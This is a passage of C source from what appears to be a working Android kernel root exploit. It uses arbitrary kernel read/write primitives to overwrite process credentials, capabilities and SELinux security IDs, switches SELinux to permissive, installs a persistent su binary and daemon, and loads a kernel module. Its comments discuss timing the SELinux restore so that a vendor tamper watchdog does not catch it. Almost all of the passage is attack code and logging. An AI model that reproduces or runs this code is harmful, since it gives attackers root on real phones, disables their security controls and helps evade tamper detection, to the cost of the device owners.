    uint8_t zero_byte = 0;
    int w1 = pipe_phys_write_data(fd, current_task_addr + 6, &zero_byte, 1);
    int w2 = pipe_phys_write_data(fd, current_task_addr + 0x2c, &zero_byte, 1);
    int w3 = 1;
    uint64_t flags_want = flags_before & ~(1ULL << 10);
    if (flags_want != flags_before) {
      w3 = pipe_write64(fd, current_task_addr, flags_want);
    }
    uint8_t after_a = 0xff, after_b = 0xff;
    pipe_phys_read_data(fd, current_task_addr + 6, &after_a, 1);
    pipe_phys_read_data(fd, current_task_addr + 0x2c, &after_b, 1);
    uint64_t flags_after = pipe_read64(fd, current_task_addr);
    int detag_ok = w1 && w2 && w3 && after_a == 0 && after_b == 0 &&
                   (flags_after & (1ULL << 10)) == 0;
    pr_info("root vr detag ok=%d tag_a=%u->%u tag_b=%u->%u "
            "flags=%016llx->%016llx\n",
            detag_ok, tag_a, after_a, tag_b, after_b,
            (unsigned long long)flags_before,
            (unsigned long long)flags_after);
    fsync(STDERR_FILENO);
    if (!detag_ok) {
      pr_warning("root vr detag incomplete task=%016llx (continuing)\n",
                 (unsigned long long)current_task_addr);
      fsync(STDERR_FILENO);
    }
  }

  /*
   * NOTE: no "self patch" here. The main process's own cred is a separate
   * COW copy and patching it needs more pipe ops on the child slab page —
   * that pipe read hangs deterministically in D state (run81/82/85, alarm
   * cannot interrupt it). The root child runs the Magica stages instead:
   * after setuid(0) succeeds it IS full root and does adb-root properties,
   * ko load and the soft reboot itself (see spawn_root_child). That is the
   * Magica upstream architecture anyway (a root process performs the
   * late-load bootstrap).
   */
  fsync(STDERR_FILENO);

  uint32_t cred_uid_after = pipe_read32(fd, current_cred_addr + CRED_UID_OFF);
  uint32_t real_uid_after =
    pipe_read32(fd, current_real_cred_addr + CRED_UID_OFF);
  uint64_t cred_caps_after[CRED_CAP_WORDS] = {0};
  uint64_t real_caps_after[CRED_CAP_WORDS] = {0};
  pipe_phys_read_data(
      fd, current_cred_addr + CRED_CAPS_OFF, cred_caps_after,
      sizeof(cred_caps_after));
  pipe_phys_read_data(
      fd, current_real_cred_addr + CRED_CAPS_OFF, real_caps_after,
      sizeof(real_caps_after));
  if (is_direct_ptr(current_cred_security_addr)) {
    uintptr_t sid_addr = current_cred_security_addr + sid_off;
    cred_sid_after = pipe_read32(fd, sid_addr);
  }
  if (is_direct_ptr(current_real_cred_security_addr)) {
    uintptr_t sid_addr = current_real_cred_security_addr + sid_off;
    real_cred_sid_after = pipe_read32(fd, sid_addr);
  }
  pr_info("root cred patched uid=%u/%u sid=%u/%u\n", cred_uid_after,
          real_uid_after, cred_sid_after, real_cred_sid_after);
  pr_info("root caps patched cred eff=%016llx/%016llx prm=%016llx/%016llx "
          "amb=%016llx/%016llx bset=%016llx/%016llx real_eff=%016llx/%016llx\n",
          (unsigned long long)cred_caps_before[CRED_CAP_EFFECTIVE],
          (unsigned long long)cred_caps_after[CRED_CAP_EFFECTIVE],
          (unsigned long long)cred_caps_before[CRED_CAP_PERMITTED],
          (unsigned long long)cred_caps_after[CRED_CAP_PERMITTED],
          (unsigned long long)cred_caps_before[CRED_CAP_AMBIENT],
          (unsigned long long)cred_caps_after[CRED_CAP_AMBIENT],
          (unsigned long long)cred_caps_before[CRED_CAP_BSET],
          (unsigned long long)cred_caps_after[CRED_CAP_BSET],
          (unsigned long long)real_caps_before[CRED_CAP_EFFECTIVE],
          (unsigned long long)real_caps_after[CRED_CAP_EFFECTIVE]);

  uint8_t permissive = 0;
  /* selinux_state is .data: configfs write (pipe write of image pages
   * panics). Verified: configfs .data write works. Gated the same way as
   * the child's setenforce: GHOSTLOCK_KEEP_ENFORCING=1 never drops the
   * global flag (child cred already has kernel sid + full caps). */
  char *keep_enf_p = getenv("GHOSTLOCK_KEEP_ENFORCING");
  int selinux_direct_ok = 1;
  if (!keep_enf_p || keep_enf_p[0] != '1') {
    selinux_direct_ok =
        kernel_write_data(fd, selinux_addr, &permissive, sizeof(permissive)) ==
        (ssize_t)sizeof(permissive);
  }
  uint8_t selinux_mid = 0xff;
  kernel_read_data(fd, selinux_addr, &selinux_mid, sizeof(selinux_mid));
  pr_info("root selinux direct write ok=%d %u->%u\n", selinux_direct_ok,
          selinux_before, selinux_mid);

  capable_head_before = kernel_read64(fd, data_addr(SECURITY_CAPABLE_HEAD));
  root_child_done = collect_root_child(fd);
  struct root_report report;
  memset(&report, 0, sizeof(report));
  if (root_shared) {
    report = root_shared->report;
  }
  capable_head_after = kernel_read64(fd, data_addr(SECURITY_CAPABLE_HEAD));
  kernel_read_data(fd, selinux_addr, &selinux_after, sizeof(selinux_after));
  pr_info("root child result done=%d uid_after=%u setgid=%d/%d setuid=%d/%d "
          "setenforce=%d/%d su=%d/%d daemon=%d su_verified=%d "
          "wallpaper=%d/%d selinux=%u->%u "
          "cap=%016llx/%016llx\n",
          root_child_done, root_uid_after, report.setgid_ret,
          report.setgid_errno, report.setuid_ret, report.setuid_errno,
          setenforce_ret, setenforce_errno, report.su_install_ret,
          report.su_install_errno, report.su_daemon_pid, report.su_verified,
          report.wallpaper_ret, report.wallpaper_errno,
          selinux_before, selinux_after,
          (unsigned long long)capable_head_before,
          (unsigned long long)capable_head_after);
  /* DETERMINISTIC enforcing restore: runs 115/117 relied on a ColorOS
   * watcher to pull enforcing back to 1 — that watcher is itself a
   * detection surface, and there is a race window while the flag sits
   * at 0. We dropped it (or the child did via setenforce); now that the
   * child is done, write the pre-exploit value back ourselves. The
   * remaining configfs ops in try_cfi_stage's fops restore already
   * worked under enforcing=1 in every run (the whole pre-root chain
   * runs enforcing).
   *
   * EXCEPTION (a.so parity, run116 fix): under GHOSTLOCK_MAGICA_SOFT_REBOOT=1
   * the parked child kills zygote AFTER this point. a.so kills zygote while
   * STILL permissive (setenforce 0 -> kill -> ColorOS init restores enforcing
   * after the framework restart). Restoring enforcing here would make the
   * deferred zygote kill happen under enforcing -> respawned framework hits
   * SELinux denials -> ColorOS tamper watchdog -> full kernel reboot (~45s).
   * So when a soft reboot is queued, KEEP permissive through the kill. */
  char *soft_rb_env = getenv("GHOSTLOCK_MAGICA_SOFT_REBOOT");
  int want_soft_rb = soft_rb_env && soft_rb_env[0] == '1';
  // AUDIT R42: keep permissive ONLY when a soft-reboot child really parked.
  int keep_permissive_for_rb =
      (root_child_done && report.magica_done && want_soft_rb);
  if (!keep_permissive_for_rb) {
    uint8_t enf = selinux_before;
    ssize_t rr =
        kernel_write_data(fd, selinux_addr, &enf, sizeof(enf));
    uint8_t chk = 0;
    kernel_read_data(fd, selinux_addr, &chk, sizeof(chk));
    /* Never exit() here: *ashmem_misc.fops is still fake (N-1b). */
    if (rr != (ssize_t)sizeof(enf) || chk != enf) {
      pr_warning("root selinux RESTORE FAILED want=%u ret=%zd readback=%u — "
                 "device left permissive (fops restore still pending, do not "
                 "exit here)\n", enf, rr, chk);
      fsync(STDERR_FILENO);
      selinux_after = chk;
      if (enf == 1) {
        pr_warning("====================================================\n"
                   "!!! REBOOT REQUIRED: SELinux restore to 1 FAILED     !!!\n"
                   "====================================================\n");
        fsync(STDERR_FILENO);
        goto fail_root; // AUDIT R42: report failure when enforcing restore failed
      }
    } else {
      pr_info("root selinux restored %u (ret=%zd chk=%u)\n", selinux_before,
              rr, chk);
      fsync(STDERR_FILENO);
      selinux_after = chk;
    }
  } else {
    pr_info("root selinux KEEP permissive for confirmed parked soft reboot\n");
    fsync(STDERR_FILENO);
  }
  /* round 30 (M-2): the final verdict used to accept `setenforce_ret == 0`
   * (SELinux dropped to permissive) as ROOT success — even though that flag
   * is also 0 when GHOSTLOCK_KEEP_ENFORCING=1 merely skipped the write, and
   * a permissive kernel is not a root channel after the child exits.
   *
   * The verdict now requires:
   *   - the cred-patch child ran to completion and its own uid/euid/gid/egid
   *     were all 0, AND
   *   - a genuine root channel survived: either the KSU module is live
   *     (report.magica_done, already double-checked via /proc/modules) or the
   *     child proved a usable su (report.su_verified).
   * report.su_verified is set only from install_embedded_su() == 1 (su blob
   * written, daemon forked, socket observed) or access("/system/bin/su",
   * X_OK) after the KSU load. Both are availability proofs, not an
   * execution proof (`su -c id`), so callers should still confirm with a real
   * su invocation; but the old permissive-only false positive is gone.
   * selinux_after is reported but no longer part of the verdict: after a
   * magica soft reboot ColorOS init restores enforcing=1, and with
   * GHOSTLOCK_KEEP_ENFORCING=1 it was never dropped. */
  return root_child_done && report.uid_after == 0 &&
         report.euid_after == 0 && report.gid_after == 0 &&
         report.egid_after == 0 &&
         (report.magica_done || report.su_verified);

fail_root:
  /* AUDIT R42: unified cleanup for install_android_root failure paths (and
   * callers' retry ladder). collect_root_child() never munmaps root_shared, so
   * munmap guarded by a non-NULL pointer (set NULL afterwards) is idempotent
   * and avoids double-munmap. */
  if (root_child_pid > 0) {
    root_kill_and_reap_bounded(root_child_pid, 5000);
    root_child_pid = -1;
  }
  if (root_ready_pipe[0] >= 0) {
    close(root_ready_pipe[0]);
    root_ready_pipe[0] = -1;
  }
  if (root_ready_pipe[1] >= 0) {
    close(root_ready_pipe[1]);
    root_ready_pipe[1] = -1;
  }
  if (root_shared) {
    munmap(root_shared, sizeof(*root_shared));
    root_shared = NULL;
  }
  if (g_kallsyms_timed_out_shm) {
    munmap((void *)g_kallsyms_timed_out_shm, 4096);
    g_kallsyms_timed_out_shm = NULL;
  }
  return 0;
}
